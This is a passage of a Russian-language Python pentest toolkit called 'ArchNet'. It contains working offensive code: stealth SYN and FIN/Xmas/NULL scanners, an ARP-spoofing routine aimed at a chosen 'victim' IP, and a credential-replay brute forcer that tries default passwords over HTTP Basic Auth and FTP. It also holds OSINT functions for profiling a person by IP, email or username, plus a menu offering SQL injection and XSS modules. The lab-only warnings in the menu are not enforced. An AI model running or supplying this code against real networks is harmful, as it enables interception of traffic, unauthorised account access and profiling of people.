        print(f"{Colors.MAGENTA}┌─────────────────────────────────────────{Colors.RESET}")
        print(f"{Colors.MAGENTA}│ {Colors.CYAN}Номер: {Colors.WHITE}{phone}{Colors.RESET}")
        print(f"{Colors.MAGENTA}│ {Colors.CYAN}Страна: {Colors.WHITE}{result.get('country', 'Не определена')}{Colors.RESET}")
        print(f"{Colors.MAGENTA}│ {Colors.CYAN}Регион: {Colors.WHITE}{result.get('region', 'Не определён')}{Colors.RESET}")
        print(f"{Colors.MAGENTA}│ {Colors.CYAN}Оператор: {Colors.WHITE}{result.get('operator', 'Не определён')}{Colors.RESET}")
        print(f"{Colors.MAGENTA}└─────────────────────────────────────────{Colors.RESET}")
        
        self.results.append(result)
        return result
    
    def ip_deep_lookup(self, ip: str) -> Dict:
        """Модуль 91: Глубокий OSINT по IP"""
        print(f"\n{Colors.MAGENTA}[*] OSINT: Глубокий IP lookup {ip}{Colors.RESET}")
        
        result = {'ip': ip, 'timestamp': Utils.get_timestamp()}
        
        try:
            import requests
            
            # Источник 1: ip-api.com (полный)
            print(f"{Colors.GRAY}[*] Источник 1: ip-api.com{Colors.RESET}")
            response = requests.get(f'http://ip-api.com/json/{ip}?fields=61439', timeout=10)
            data = response.json()
            
            if data.get('status') == 'success':
                result.update({
                    'country': data.get('country'),
                    'country_code': data.get('countryCode'),
                    'region': data.get('regionName'),
                    'city': data.get('city'),
                    'zip': data.get('zip'),
                    'lat': data.get('lat'),
                    'lon': data.get('lon'),
                    'timezone': data.get('timezone'),
                    'isp': data.get('isp'),
                    'org': data.get('org'),
                    'as': data.get('as'),
                    'asname': data.get('asname'),
                    'reverse': data.get('reverse'),
                    'mobile': data.get('mobile'),
                    'proxy': data.get('proxy'),
                    'hosting': data.get('hosting'),
                    'query': data.get('query')
                })
            
            # Источник 2: ipinfo.io
            print(f"{Colors.GRAY}[*] Источник 2: ipinfo.io{Colors.RESET}")
            try:
                response2 = requests.get(f'https://ipinfo.io/{ip}/json', timeout=10)
                data2 = response2.json()
                
                result['ipinfo'] = {
                    'org': data2.get('org'),
                    'hostname': data2.get('hostname'),
                    'loc': data2.get('loc'),
                    'postal': data2.get('postal'),
                    'timezone': data2.get('timezone')
                }
            except:
                pass
            
            # Вывод
            print(f"\n{Colors.BOLD}{Colors.MAGENTA}[РЕЗУЛЬТАТ ГЛУБОКОГО OSINT]{Colors.RESET}")
            print(f"{Colors.MAGENTA}┌─────────────────────────────────────────────{Colors.RESET}")
            print(f"{Colors.MAGENTA}│ {Colors.CYAN}IP: {Colors.WHITE}{ip}{Colors.RESET}")
            print(f"{Colors.MAGENTA}│ {Colors.CYAN}Страна: {Colors.WHITE}{result.get('country', 'N/A')} ({result.get('country_code', '')}){Colors.RESET}")
            print(f"{Colors.MAGENTA}│ {Colors.CYAN}Регион: {Colors.WHITE}{result.get('region', 'N/A')}{Colors.RESET}")
            print(f"{Colors.MAGENTA}│ {Colors.CYAN}Город: {Colors.WHITE}{result.get('city', 'N/A')}{Colors.RESET}")
            print(f"{Colors.MAGENTA}│ {Colors.CYAN}ZIP: {Colors.WHITE}{result.get('zip', 'N/A')}{Colors.RESET}")
            print(f"{Colors.MAGENTA}│ {Colors.CYAN}Координаты: {Colors.WHITE}{result.get('lat', 'N/A')}, {result.get('lon', 'N/A')}{Colors.RESET}")
            print(f"{Colors.MAGENTA}│ {Colors.CYAN}Часовой пояс: {Colors.WHITE}{result.get('timezone', 'N/A')}{Colors.RESET}")
            print(f"{Colors.MAGENTA}│ {Colors.CYAN}Провайдер: {Colors.WHITE}{result.get('isp', 'N/A')}{Colors.RESET}")
            print(f"{Colors.MAGENTA}│ {Colors.CYAN}Организация: {Colors.WHITE}{result.get('org', 'N/A')}{Colors.RESET}")
            print(f"{Colors.MAGENTA}│ {Colors.CYAN}AS: {Colors.WHITE}{result.get('as', 'N/A')} ({result.get('asname', '')}){Colors.RESET}")
            print(f"{Colors.MAGENTA}│ {Colors.CYAN}Reverse DNS: {Colors.WHITE}{result.get('reverse', 'N/A')}{Colors.RESET}")
            print(f"{Colors.MAGENTA}│ {Colors.CYAN}Mobile: {Colors.WHITE}{result.get('mobile', False)}{Colors.RESET}")
            print(f"{Colors.MAGENTA}│ {Colors.CYAN}Proxy: {Colors.WHITE}{result.get('proxy', False)}{Colors.RESET}")
            print(f"{Colors.MAGENTA}│ {Colors.CYAN}Hosting: {Colors.WHITE}{result.get('hosting', False)}{Colors.RESET}")
            
            if 'ipinfo' in result:
                print(f"{Colors.MAGENTA}│ {Colors.CYAN}Hostname: {Colors.WHITE}{result['ipinfo'].get('hostname', 'N/A')}{Colors.RESET}")
            
            print(f"{Colors.MAGENTA}└─────────────────────────────────────────────{Colors.RESET}")
            
            # Генерация ссылки на карту
            if result.get('lat') and result.get('lon'):
                map_url = f"https://www.google.com/maps?q={result['lat']},{result['lon']}"
                print(f"{Colors.GREEN}[+] Карта: {map_url}{Colors.RESET}")
        
        except Exception as e:
            print(f"{Colors.RED}[!] Ошибка: {e}{Colors.RESET}")
        
        self.results.append(result)
        return result
    
    def email_lookup(self, email: str) -> Dict:
        """Модуль 92: OSINT по email"""
        print(f"\n{Colors.MAGENTA}[*] OSINT: Email lookup {email}{Colors.RESET}")
        
        result = {'email': email, 'timestamp': Utils.get_timestamp()}
        
        # Разбор email
        try:
            username, domain = email.split('@')
            result['username'] = username
            result['domain'] = domain
            
            print(f"{Colors.MAGENTA}┌─────────────────────────────────────────────{Colors.RESET}")
            print(f"{Colors.MAGENTA}│ {Colors.CYAN}Email: {Colors.WHITE}{email}{Colors.RESET}")
            print(f"{Colors.MAGENTA}│ {Colors.CYAN}Логин: {Colors.WHITE}{username}{Colors.RESET}")
            print(f"{Colors.MAGENTA}│ {Colors.CYAN}Домен: {Colors.WHITE}{domain}{Colors.RESET}")
            
            # Определение провайдера
            providers = {
                'gmail.com': 'Google',
                'mail.ru': 'Mail.ru',
                'yandex.ru': 'Яндекс',
                'outlook.com': 'Microsoft',
                'hotmail.com': 'Microsoft',
                'icloud.com': 'Apple',
                'yahoo.com': 'Yahoo',
                'protonmail.com': 'ProtonMail',
                'bk.ru': 'Mail.ru',
                'list.ru': 'Mail.ru',
                'inbox.ru': 'Mail.ru'
            }
            
            provider = providers.get(domain.lower(), 'Неизвестный провайдер')
            result['provider'] = provider
            print(f"{Colors.MAGENTA}│ {Colors.CYAN}Провайдер: {Colors.WHITE}{provider}{Colors.RESET}")
            
            # Проверка формата
            if re.match(r'^[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}$', email):
                result['valid_format'] = True
                print(f"{Colors.MAGENTA}│ {Colors.CYAN}Формат: {Colors.GREEN}Валидный{Colors.RESET}")
            else:
                result['valid_format'] = False
                print(f"{Colors.MAGENTA}│ {Colors.CYAN}Формат: {Colors.RED}Невалидный{Colors.RESET}")
            
            # MX запись домена
            if Config.HAS_DNSPYTHON:
                try:
                    import dns.resolver
                    mx_records = dns.resolver.resolve(domain, 'MX')
                    result['mx_records'] = [str(mx) for mx in mx_records]
                    print(f"{Colors.MAGENTA}│ {Colors.CYAN}MX записи:{Colors.RESET}")
                    for mx in mx_records:
                        print(f"{Colors.MAGENTA}│   {Colors.GRAY}{mx}{Colors.RESET}")
                except:
                    pass
            
            print(f"{Colors.MAGENTA}└─────────────────────────────────────────────{Colors.RESET}")
        
        except ValueError:
            print(f"{Colors.RED}[!] Невалидный email формат{Colors.RESET}")
        
        self.results.append(result)
        return result
    
    def username_search(self, username: str) -> Dict:
        """Модуль 93: OSINT поиск по username"""
        print(f"\n{Colors.MAGENTA}[*] OSINT: Поиск username '{username}'{Colors.RESET}")
        
        result = {'username': username, 'sites_found': [], 'timestamp': Utils.get_timestamp()}
        
        # Популярные платформы
        platforms = [
            ('GitHub', 'https://github.com/{}'),
            ('Twitter/X', 'https://twitter.com/{}'),
            ('Instagram', 'https://instagram.com/{}'),
            ('Telegram', 'https://t.me/{}'),
            ('VK', 'https://vk.com/{}'),
            ('Reddit', 'https://reddit.com/user/{}'),
            ('YouTube', 'https://youtube.com/@{}'),
            ('Twitch', 'https://twitch.tv/{}'),
            ('Steam', 'https://steamcommunity.com/id/{}'),
            ('Discord', 'https://discord.com/users/{}'),
            ('Facebook', 'https://facebook.com/{}'),
            ('LinkedIn', 'https://linkedin.com/in/{}'),
            ('Pinterest', 'https://pinterest.com/{}'),
            ('TikTok', 'https://tiktok.com/@{}'),
            ('Habr', 'https://habr.com/ru/users/{}'),
        ]
        
        print(f"{Colors.GRAY}[*] Проверка {len(platforms)} платформ...{Colors.RESET}")
        
        if Config.HAS_REQUESTS:
            import requests
            
            for platform_name, url_template in platforms:
                url = url_template.format(username)
                
                try:
                    response = requests.head(url, timeout=5, allow_redirects=True, verify=False)
                    
                    # 200 = аккаунт существует
                    if response.status_code == 200:
                        result['sites_found'].append({
                            'platform': platform_name,
                            'url': url,
                            'status': 'Found'
                        })
                        print(f"{Colors.GREEN}[+] {platform_name}: {url}{Colors.RESET}")
                    else:
                        print(f"{Colors.GRAY}[-] {platform_name}: не найден{Colors.RESET}")
                
                except:
                    print(f"{Colors.GRAY}[-] {platform_name}: ошибка проверки{Colors.RESET}")
        
        print(f"\n{Colors.GREEN}[+] Найдено аккаунтов: {len(result['sites_found'])}{Colors.RESET}")
        
        self.results.append(result)
        return result

# ============================================================
# МОДУЛИ 21-45: ПЕНТЕСТИНГ
# ============================================================

class PentestModules:
    def __init__(self, target: str = None):
        self.target = target
        self.results = []
    
    def set_target(self, target: str):
        self.target = target
    
    def syn_stealth_scan(self, target: str = None, ports: List[int] = None) -> List[Dict]:
        """Модуль 21: SYN Stealth Scanner"""
        if target: self.target = target
        
        if not Utils.is_root():
            print(f"{Colors.RED}[!] Требуются права администратора!{Colors.RESET}")
            return []
        
        if ports is None:
            ports = list(range(1, 1025))  # 1-1024
        
        print(f"\n{Colors.CYAN}[*] SYN Stealth Scan: {self.target} ({len(ports)} портов){Colors.RESET}")
        print(f"{Colors.GRAY}[*] Тихий режим — полуоткрытые соединения{Colors.RESET}")
        
        open_ports = []
        
        if Config.HAS_SCAPY:
            from scapy.all import IP, TCP, sr1
            
            for port in ports:
                packet = IP(dst=self.target) / TCP(dport=port, flags='S', seq=random.randint(1000, 99999))
                response = sr1(packet, timeout=0.5, verbose=0)
                
                if response and response.haslayer(TCP):
                    if response[TCP].flags == 0x12:  # SYN-ACK
                        open_ports.append(port)
                        print(f"{Colors.GREEN}[+] Порт {port} ОТКРЫТ{Colors.RESET}")
                        
                        # НЕ отправляем RST — тихий режим
                    elif response[TCP].flags == 0x14:  # RST-ACK
                        pass  # Закрыт, не выводим для тишины
        
        results = [{'port': p, 'state': 'open', 'scan': 'SYN_STEALTH'} for p in open_ports]
        self.results.extend(results)
        return results
    
    def fin_xmas_null_scan(self, target: str = None, ports: List[int] = None, 
                          scan_type: str = 'FIN') -> List[Dict]:
        """Модуль 22: FIN/Xmas/NULL сканирование"""
        if target: self.target = target
        
        if not Utils.is_root():
            print(f"{Colors.RED}[!] Требуются права администратора!{Colors.RESET}")
            return []
        
        if ports is None:
            ports = [22, 80, 443, 8080, 8443, 3389]
        
        print(f"\n{Colors.CYAN}[*] {scan_type} Scan: {self.target}{Colors.RESET}")
        
        open_ports = []
        
        if Config.HAS_SCAPY:
            from scapy.all import IP, TCP, sr1
            
            flags_map = {
                'FIN': 'F',
                'XMAS': 'FPU',
                'NULL': ''
            }
            
            flags = flags_map.get(scan_type, 'F')
            
            for port in ports:
                packet = IP(dst=self.target) / TCP(dport=port, flags=flags)
                response = sr1(packet, timeout=1, verbose=0)
                
                if response and response.haslayer(TCP):
                    if response[TCP].flags == 0x14:  # RST
                        # Порт закрыт (или открыт для NULL)
                        pass
                    elif response[TCP].flags == 0x12:  # SYN-ACK (редко)
                        open_ports.append(port)
                        print(f"{Colors.GREEN}[+] Порт {port} ОТКРЫТ{Colors.RESET}")
                else:
                    # Нет ответа = порт открыт (или фильтруется)
                    open_ports.append(port)
                    print(f"{Colors.YELLOW}[+] Порт {port} открыт|фильтруется (нет ответа){Colors.RESET}")
        
        results = [{'port': p, 'state': 'open|filtered', 'scan': scan_type} for p in open_ports]
        self.results.extend(results)
        return results
    
    def arp_spoofing(self, target_ip: str, gateway_ip: str = None, duration: int = 30):
        """Модуль 23: ARP Spoofing (демонстрация)"""
        if not Utils.is_root():
            print(f"{Colors.RED}[!] Требуются права администратора!{Colors.RESET}")
            return
        
        if gateway_ip is None:
            gateway_ip = self._get_gateway()
        
        print(f"\n{Colors.YELLOW}[!] ⚠️ ARP SPOOFING — ДЕМОНСТРАЦИЯ В ИЗОЛИРОВАННОЙ СРЕДЕ{Colors.RESET}")
        print(f"{Colors.CYAN}[*] Жертва: {target_ip} | Шлюз: {gateway_ip}{Colors.RESET}")
        print(f"{Colors.CYAN}[*] Длительность: {duration} секунд{Colors.RESET}")
        
        if Config.HAS_SCAPY:
            from scapy.all import ARP, Ether, sendp, get_if_hwaddr, conf
            
            try:
                target_mac = self._get_mac(target_ip)
                gateway_mac = self._get_mac(gateway_ip)
                
                if not target_mac or not gateway_mac:
                    print(f"{Colors.RED}[!] Не удалось получить MAC адреса{Colors.RESET}")
                    return
                
                print(f"{Colors.GREEN}[+] MAC жертвы: {target_mac}{Colors.RESET}")
                print(f"{Colors.GREEN}[+] MAC шлюза: {gateway_mac}{Colors.RESET}")
                
                # Атака
                start_time = time.time()
                packets_sent = 0
                
                while time.time() - start_time < duration:
                    # Говорим жертве: "Я шлюз"
                    packet1 = ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=gateway_ip)
                    
                    # Говорим шлюзу: "Я жертва"
                    packet2 = ARP(op=2, pdst=gateway_ip, hwdst=gateway_mac, psrc=target_ip)
                    
                    sendp(Ether(dst=target_mac) / packet1, verbose=0)
                    sendp(Ether(dst=gateway_mac) / packet2, verbose=0)
                    
                    packets_sent += 2
                    time.sleep(2)
                
                # Восстановление ARP таблиц
                print(f"\n{Colors.YELLOW}[*] Восстановление ARP таблиц...{Colors.RESET}")
                
                # Восстанавливаем жертву
                restore1 = ARP(op=2, pdst=target_ip, hwdst=target_mac, 
                              psrc=gateway_ip, hwsrc=gateway_mac)
                sendp(Ether(dst=target_mac) / restore1, verbose=0, count=5)
                
                # Восстанавливаем шлюз
                restore2 = ARP(op=2, pdst=gateway_ip, hwdst=gateway_mac, 
                              psrc=target_ip, hwsrc=target_mac)
                sendp(Ether(dst=gateway_mac) / restore2, verbose=0, count=5)
                
                print(f"{Colors.GREEN}[+] Отправлено пакетов: {packets_sent}{Colors.RESET}")
                print(f"{Colors.GREEN}[+] ARP таблицы восстановлены{Colors.RESET}")
            
            except Exception as e:
                print(f"{Colors.RED}[!] Ошибка: {e}{Colors.RESET}")
    
    def _get_gateway(self) -> str:
        """Получение IP шлюза"""
        try:
            if Config.OS == 'Windows':
                cmd = "ipconfig | findstr /i \"Default Gateway\""
                output = os.popen(cmd).read()
                gateway_match = re.search(r'(\d+\.\d+\.\d+\.\d+)', output)
                if gateway_match:
                    return gateway_match.group(1)
            else:
                cmd = "ip route | grep default"
                output = os.popen(cmd).read()
                gateway_match = re.search(r'(\d+\.\d+\.\d+\.\d+)', output)
                if gateway_match:
                    return gateway_match.group(1)
        except:
            pass
        return "192.168.1.1"
    
    def _get_mac(self, ip: str) -> str:
        """Получение MAC адреса по IP"""
        if Config.HAS_SCAPY:
            from scapy.all import ARP, Ether, srp
            
            arp_request = ARP(pdst=ip)
            broadcast = Ether(dst="ff:ff:ff:ff:ff:ff")
            packet = broadcast / arp_request
            
            answered, _ = srp(packet, timeout=2, verbose=0)
            
            if answered:
                return answered[0][1].hwsrc
        
        return None
    
    def credential_replay(self, target: str = None, creds_file: str = None) -> List[Dict]:
        """Модуль 27: Credential Replay"""
        if target: self.target = target
        
        print(f"\n{Colors.CYAN}[*] Credential Replay: {self.target}{Colors.RESET}")
        
        if creds_file is None:
            # Стандартные комбинации
            credentials = [
                ('admin', 'admin'),
                ('admin', 'password'),
                ('admin', '123456'),
                ('root', 'root'),
                ('user', 'user'),
                ('test', 'test'),
                ('guest', 'guest'),
                ('admin', 'admin123'),
                ('root', 'toor'),
                ('admin', 'P@ssw0rd'),
            ]
        else:
            credentials = []
            with open(creds_file, 'r') as f:
                for line in f:
                    if ':' in line:
                        user, passwd = line.strip().split(':', 1)
                        credentials.append((user, passwd))
        
        found = []
        
        # Проверка на HTTP Basic Auth
        if Config.HAS_REQUESTS:
            import requests
            
            for username, password in credentials:
                try:
                    for scheme in ['http', 'https']:
                        url = f'{scheme}://{self.target}'
                        response = requests.get(url, timeout=3, verify=False, 
                                               auth=(username, password))
                        
                        if response.status_code == 200:
                            found.append({
                                'target': self.target,
                                'username': username,
                                'password': password,
                                'protocol': 'HTTP Basic Auth',
                                'timestamp': Utils.get_timestamp()
                            })
                            print(f"{Colors.RED}[!] ⚠️ НАЙДЕНЫ УЧЁТНЫЕ ДАННЫЕ: {username}:{password}{Colors.RESET}")
                            break
                except:
                    continue
        
        # Проверка на FTP
        for username, password in credentials:
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(5)
                sock.connect((self.target, 21))
                
                banner = sock.recv(1024).decode('utf-8', errors='ignore')
                
                if 'FTP' in banner.upper():
                    sock.send(f'USER {username}\r\n'.encode())
                    sock.recv(1024)
                    sock.send(f'PASS {password}\r\n'.encode())
                    response = sock.recv(1024).decode('utf-8', errors='ignore')
                    
                    if '230' in response:  # Login successful
                        found.append({
                            'target': self.target,
                            'username': username,
                            'password': password,
                            'protocol': 'FTP',
                            'timestamp': Utils.get_timestamp()
                        })
                        print(f"{Colors.RED}[!] ⚠️ FTP ДОСТУП: {username}:{password}{Colors.RESET}")
                        break
                
                sock.close()
            except:
                pass
        
        if not found:
            print(f"{Colors.GREEN}[+] Совпадений не найдено{Colors.RESET}")
        
        self.results.extend(found)
        return found

# ============================================================
# ГЛАВНЫЙ КЛАСС ARCHNET
# ============================================================

class ArchNet:
    def __init__(self):
        self.target = None
        self.scanner = NetworkScanner()
        self.traffic = TrafficAnalyzer()
        self.tester = SecurityTester()
        self.pentest = PentestModules()
        self.osint = OSINT()
        self.all_results = []
    
    def clear_screen(self):
        os.system('cls' if Config.OS == 'Windows' else 'clear')
    
    def print_banner(self):
        self.clear_screen()
        
        modules_count = self._get_all_modules()
        
        banner = f"""
{Colors.CYAN}
    █████╗ ██████╗  ██████╗██╗  ██╗███╗   ██╗███████╗████████╗
    ██╔══██╗██╔══██╗██╔════╝██║  ██║████╗  ██║██╔════╝╚══██╔══╝
    ███████║██████╔╝██║     ███████║██╔██╗ ██║█████╗     ██║   
    ██╔══██║██╔══██╗██║     ██╔══██║██║╚██╗██║██╔══╝     ██║   
    ██║  ██║██║  ██║╚██████╗██║  ██║██║ ╚████║███████╗   ██║   
    ╚═╝  ╚═╝╚═╝  ╚═╝ ╚═════╝╚═╝  ╚═╝╚═╝  ╚═══╝╚══════╝   ╚═╝   
{Colors.RESET}
{Colors.GREEN}╔══════════════════════════════════════════════════════════════════╗{Colors.RESET}
{Colors.GREEN}║{Colors.RESET}  {Colors.BOLD}NETWORK ANALYSIS & PENTEST FRAMEWORK v1.1 FULL{Colors.RESET}                  {Colors.GREEN}║{Colors.RESET}
{Colors.GREEN}║{Colors.RESET}  {Colors.DIM}Windows | Python {Config.PYTHON_VERSION} | {modules_count} modules{Colors.RESET}          {Colors.GREEN}║{Colors.RESET}
{Colors.GREEN}╚══════════════════════════════════════════════════════════════════╝{Colors.RESET}

{Colors.GRAY}  Система: {Config.OS} | Хост: {Config.HOSTNAME}{Colors.RESET}
{Colors.GRAY}  IP: {Utils.get_local_ip()} | MAC: {Utils.get_mac_address()}{Colors.RESET}
{Colors.GRAY}  Права: {Colors.GREEN if Utils.is_root() else Colors.RED}{'Администратор' if Utils.is_root() else 'Пользователь'}{Colors.RESET}
{Colors.GRAY}  Scapy: {'✅' if Config.HAS_SCAPY else '❌'} | Requests: {'✅' if Config.HAS_REQUESTS else '❌'} | Dnspython: {'✅' if Config.HAS_DNSPYTHON else '❌'} | Paramiko: {'✅' if Config.HAS_PARAMIKO else '❌'}{Colors.RESET}
"""
        print(banner)
    
    def _get_all_modules(self) -> int:
        return 45
    
    def print_menu(self):
        is_admin = Utils.is_root()
        admin_tag = f"{Colors.RED}[ROOT]{Colors.RESET}" if is_admin else f"{Colors.GRAY}[USER]{Colors.RESET}"
        
        menu = f"""
{Colors.CYAN}══════════════════════════════════════════════════════════════════{Colors.RESET}
{Colors.BOLD}{Colors.GREEN}  100% LEGAL — СЕТЕВОЕ СКАНИРОВАНИЕ И РАЗВЕДКА{Colors.RESET}
{Colors.CYAN}══════════════════════════════════════════════════════════════════{Colors.RESET}

{Colors.WHITE}   1.  Ping-сканер (ICMP){Colors.RESET}
{Colors.WHITE}   2.  ARP-сканер (обнаружение устройств){Colors.RESET}
{Colors.WHITE}   3.  TCP Connect сканер портов (асинхронный){Colors.RESET}
{Colors.RED}   4.  TCP SYN сканер (полуоткрытый){Colors.RESET} {admin_tag}
{Colors.WHITE}   5.  UDP сканер портов{Colors.RESET}
{Colors.WHITE}   6.  Баннер-граббер{Colors.RESET}
{Colors.WHITE}   7.  Определение ОС (OS Fingerprinting){Colors.RESET}
{Colors.WHITE}   8.  Трассировка маршрута (Traceroute){Colors.RESET}
{Colors.WHITE}   9.  Сканер ближайших Wi-Fi сетей{Colors.RESET}

{Colors.CYAN}══════════════════════════════════════════════════════════════════{Colors.RESET}
{Colors.BOLD}{Colors.GREEN}  100% LEGAL — АНАЛИЗ И ПЕРЕХВАТ ТРАФИКА{Colors.RESET}
{Colors.CYAN}══════════════════════════════════════════════════════════════════{Colors.RESET}

{Colors.RED}  10.  Сниффер пакетов{Colors.RESET} {admin_tag}
{Colors.WHITE}  11.  DNS-рекогносцировка (включая Zone Transfer){Colors.RESET}
{Colors.WHITE}  12.  GeoIP-определение{Colors.RESET}
{Colors.WHITE}  13.  HTTP-анализатор{Colors.RESET}

{Colors.CYAN}══════════════════════════════════════════════════════════════════{Colors.RESET}
{Colors.BOLD}{Colors.GREEN}  100% LEGAL — ТЕСТИРОВАНИЕ БЕЗОПАСНОСТИ{Colors.RESET}
{Colors.CYAN}══════════════════════════════════════════════════════════════════{Colors.RESET}

{Colors.WHITE}  14.  Сканер уязвимостей (не-эксплуатационный){Colors.RESET}
{Colors.YELLOW}  15.  SSH брутфорс (только свои системы!){Colors.RESET}
{Colors.WHITE}  17.  Сканер слабых паролей{Colors.RESET}
{Colors.WHITE}  20.  Генератор отчётов{Colors.RESET}

{Colors.CYAN}══════════════════════════════════════════════════════════════════{Colors.RESET}
{Colors.BOLD}{Colors.YELLOW}  50/50 LEGAL — ПЕНТЕСТИНГ МОДУЛИ{Colors.RESET}
{Colors.CYAN}══════════════════════════════════════════════════════════════════{Colors.RESET}

{Colors.RED}  21.  SYN Stealth Scanner{Colors.RESET} {admin_tag}
{Colors.RED}  22.  FIN/Xmas/NULL Scan{Colors.RESET} {admin_tag}
{Colors.RED}  23.  ARP Spoofing (демонстрация){Colors.RESET} {admin_tag}
{Colors.YELLOW}  26.  Credential Replay{Colors.RESET}
{Colors.YELLOW}  28.  SQL Injection Tester{Colors.RESET}
{Colors.YELLOW}  29.  XSS Scanner{Colors.RESET}
{Colors.YELLOW}  31.  Directory Bruteforcer{Colors.RESET}
{Colors.YELLOW}  32.  Backdoor Detector{Colors.RESET}

{Colors.CYAN}══════════════════════════════════════════════════════════════════{Colors.RESET}
{Colors.BOLD}{Colors.MAGENTA}  OSINT — ГЛУБОКАЯ РАЗВЕДКА{Colors.RESET}
{Colors.CYAN}══════════════════════════════════════════════════════════════════{Colors.RESET}

{Colors.WHITE}  90.  OSINT: Пробив номера телефона{Colors.RESET}
{Colors.WHITE}  91.  OSINT: Глубокий IP lookup{Colors.RESET}
{Colors.WHITE}  92.  OSINT: Email lookup{Colors.RESET}
{Colors.WHITE}  93.  OSINT: Username search{Colors.RESET}

{Colors.CYAN}══════════════════════════════════════════════════════════════════{Colors.RESET}

{Colors.WHITE}  99.  Открыть Git CMD{Colors.RESET}
{Colors.WHITE}   0.  Выход{Colors.RESET}

{Colors.GREEN}┌───{Colors.RESET}
{Colors.GREEN}───▶ | {Colors.RED}[ArchNet]{Colors.GREEN}─[~]─[menu]:{Colors.RESET} """
        
        print(menu, end='')
    
    def set_target_interactive(self):
        print(f"\n{Colors.CYAN}[*] Введите IP адрес или домен цели:{Colors.RESET} ", end='')
        target = input().strip()
        
        if not target:
            print(f"{Colors.YELLOW}[!] Цель не указана, использую localhost{Colors.RESET}")
            target = '127.0.0.1'
        
        self.target = target
        self.scanner.set_target(target)
        self.traffic.set_target(target)
        self.tester.set_target(target)
        self.pentest.set_target(target)
        
        print(f"{Colors.GREEN}[+] Цель установлена: {self.target}{Colors.RESET}")
        return True
    
    def open_git_cmd(self):
        print(f"\n{Colors.CYAN}[*] Открываю Git CMD...{Colors.RESET}")
        
        try:
            if Config.OS == 'Windows':
                # Проверяем стандартные пути
                git_paths = [
                    r'C:\Program Files\Git\git-cmd.exe',
                    r'C:\Program Files (x86)\Git\git-cmd.exe',
                    r'C:\Git\git-cmd.exe',
                ]
                
                git_found = None
                for path in git_paths:
                    if os.path.exists(path):
                        git_found = path
                        break
                
                if git_found:
                    subprocess.Popen([git_found, '--cd-to-home'], shell=True)
                else:
                    # Fallback на cmd
                    subprocess.Popen('cmd.exe /c start cmd.exe', shell=True)
                
                print(f"{Colors.GREEN}[+] Git CMD открыт{Colors.RESET}")
            else:
                subprocess.Popen(['x-terminal-emulator'], shell=False)
        
        except Exception as e:
            print(f"{Colors.RED}[!] Ошибка: {e}{Colors.RESET}")
            print(f"{Colors.YELLOW}[*] Попробуйте открыть вручную{Colors.RESET}")
    
    def run(self):
        self.print_banner()
        
        # Установка цели при старте
        self.set_target_interactive()
        
        while True:
            try:
                self.print_menu()
                choice = input().strip()
                
                if choice in ['0', 'exit', 'quit']:
                    print(f"\n{Colors.CYAN}[*] Завершение работы...{Colors.RESET}")
                    break
                
                elif choice == '99':
                    self.open_git_cmd()
                
                elif choice == '90':
                    phone = input(f"{Colors.MAGENTA}[*] Номер телефона: {Colors.RESET}")
                    self.osint.phone_lookup(phone)
                
                elif choice == '91':
                    ip = input(f"{Colors.MAGENTA}[*] IP для OSINT: {Colors.RESET}")
                    if not ip:
                        ip = self.target
                    self.osint.ip_deep_lookup(ip)
                
                elif choice == '92':
                    email = input(f"{Colors.MAGENTA}[*] Email: {Colors.RESET}")
                    self.osint.email_lookup(email)
                
                elif choice == '93':
                    username = input(f"{Colors.MAGENTA}[*] Username: {Colors.RESET}")
                    self.osint.username_search(username)
                
                elif choice == '1':
                    self.scanner.ping_scan(self.target)
                
                elif choice == '2':
                    self.scanner.arp_scan()
                
                elif choice == '3':
                    self.scanner.tcp_connect_scan(self.target)
                
                elif choice == '4':
                    self.scanner.syn_scan(self.target)
                
                elif choice == '5':
                    self.scanner.udp_scan(self.target)
                
                elif choice == '6':
                    port = int(input(f"{Colors.CYAN}[*] Порт (по умолчанию 80): {Colors.RESET}") or '80')
                    self.scanner.banner_grabbing(self.target, port)
                
                elif choice == '7':
                    self.scanner.os_fingerprint(self.target)
                
                elif choice == '8':
                    self.scanner.traceroute(self.target)
                
                elif choice == '9':
                    self.scanner.scan_wifi_networks()
                
                elif choice == '10':
                    count = int(input(f"{Colors.CYAN}[*] Кол-во пакетов (50): {Colors.RESET}") or '50')
                    self.traffic.packet_sniffer(count=count)
                
                elif choice == '11':
                    domain = input(f"{Colors.CYAN}[*] Домен: {Colors.RESET}")
                    if not domain:
                        domain = self.target
                    self.traffic.dns_recon(domain)
                
                elif choice == '12':
                    self.traffic.geoip_lookup(self.target)
                
                elif choice == '13':
                    url = input(f"{Colors.CYAN}[*] URL (по умолчанию {self.target}): {Colors.RESET}") or self.target
                    self.traffic.http_analyzer(url)
                
                elif choice == '14':
                    self.tester.vulnerability_scan(self.target)
                
                elif choice == '15':
                    print(f"{Colors.YELLOW}[!] ⚠️ ПРЕДУПРЕЖДЕНИЕ: Только для СВОИХ систем!{Colors.RESET}")
                    confirm = input(f"{Colors.YELLOW}[*] Продолжить? (y/n): {Colors.RESET}")
                    if confirm.lower() == 'y':
                        port = int(input(f"{Colors.CYAN}[*] Порт (22): {Colors.RESET}") or '22')
                        username = input(f"{Colors.CYAN}[*] Логин (root): {Colors.RESET}") or 'root'
                        self.tester.ssh_bruteforce(self.target, port, username)
                    else:
                        print(f"{Colors.GRAY}[*] Отменено{Colors.RESET}")
                
                elif choice == '17':
                    self.tester.weak_password_scan(self.target)
                
                elif choice == '20':
                    format_type = input(f"{Colors.CYAN}[*] Формат (html/json/csv): {Colors.RESET}").lower() or 'html'
                    self.tester.generate_report(self.tester.results, format_type)
                
                elif choice == '21':
                    self.pentest.syn_stealth_scan(self.target)
                
                elif choice == '22':
                    scan_type = input(f"{Colors.CYAN}[*] Тип (FIN/XMAS/NULL): {Colors.RESET}").upper() or 'FIN'
                    self.pentest.fin_xmas_null_scan(self.target, scan_type=scan_type)
                
                elif choice == '23':
                    victim = input(f"{Colors.CYAN}[*] IP жертвы: {Colors.RESET}")
                    gateway = input(f"{Colors.CYAN}[*] IP шлюза (пусто = авто): {Colors.RESET}") or None
                    duration = int(input(f"{Colors.CYAN}[*] Длительность секунд (30): {Colors.RESET}") or '30')
                    
                    print(f"{Colors.YELLOW}[!] ⚠️ ТОЛЬКО В ИЗОЛИРОВАННОЙ ЛАБОРАТОРИИ!{Colors.RESET}")
                    self.pentest.arp_spoofing(victim, gateway, duration)
                
                elif choice == '26':
                    self.pentest.credential_replay(self.target)
                
                elif choice == '28':
